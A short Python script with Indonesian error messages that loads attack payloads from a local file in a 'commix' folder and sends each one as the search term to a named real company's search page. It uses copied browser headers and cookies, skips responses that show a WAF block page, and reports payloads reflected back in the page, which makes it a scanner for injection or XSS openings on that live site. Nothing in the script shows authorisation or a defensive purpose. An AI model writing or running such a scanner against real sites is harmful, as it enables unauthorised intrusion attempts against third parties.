import requests

def read_payloads(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8') as f:
            return f.read().splitlines()
    except UnicodeDecodeError:
        print("Error: Gagal membaca file karena encoding yang tidak cocok.")
    except FileNotFoundError:
        print("Error: File tidak ditemukan.")
    return []

def send_request(payload):
    base_url = "https://www.envolvevision.com/search.html"
    headers = {
        "Host": "www.envolvevision.com",
        "Cookie": "AMCV_E264EA7B5444D3850A4C98A1%40AdobeOrg=179643557%7CMCIDTS%7C20245%7CMCMID%7C00699372829790647144421218223817179583%7CMCAID%7CNONE%7CMCOPTOUT-1749114662s%7CNONE%7CvVersion%7C5.5.0; s_gpv=envolvevision|home; AMCVS_E264EA7B5444D3850A4C98A1%40AdobeOrg=1",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:139.0) Gecko/20100101 Firefox/139.0",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate, br",
        "Referer": "https://www.envolvevision.com/",
        "Dnt": "1",
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Dest": "document",
        "Sec-Fetch-Mode": "navigate",
        "Sec-Fetch-Site": "same-origin",
        "Sec-Fetch-User": "?1",
        "Priority": "u=0, i",
        "Te": "trailers"
    }

    params = {
        "searchTerm": payload
    }

    try:
        response = requests.get(base_url, headers=headers, params=params, timeout=10)
        if response.status_code == 200:
            content = response.text.lower()
            if "request blocked" not in content and "403 error" not in content:
                if payload.lower() in content:
                    print(f"[OK] Payload: {payload} -> Length: {len(response.text)}")
    except requests.exceptions.RequestException as e:
        print(f"Error request dengan payload '{payload}': {e}")

def main():
    file_path = "C:\\Users\\Darel\\commix\\payload.txt"
    payloads = read_payloads(file_path)
    if not payloads:
        print("Tidak ada payload yang ditemukan atau gagal membaca file.")
        return

    for payload in payloads:
        send_request(payload)

if __name__ == "__main__":
    main()
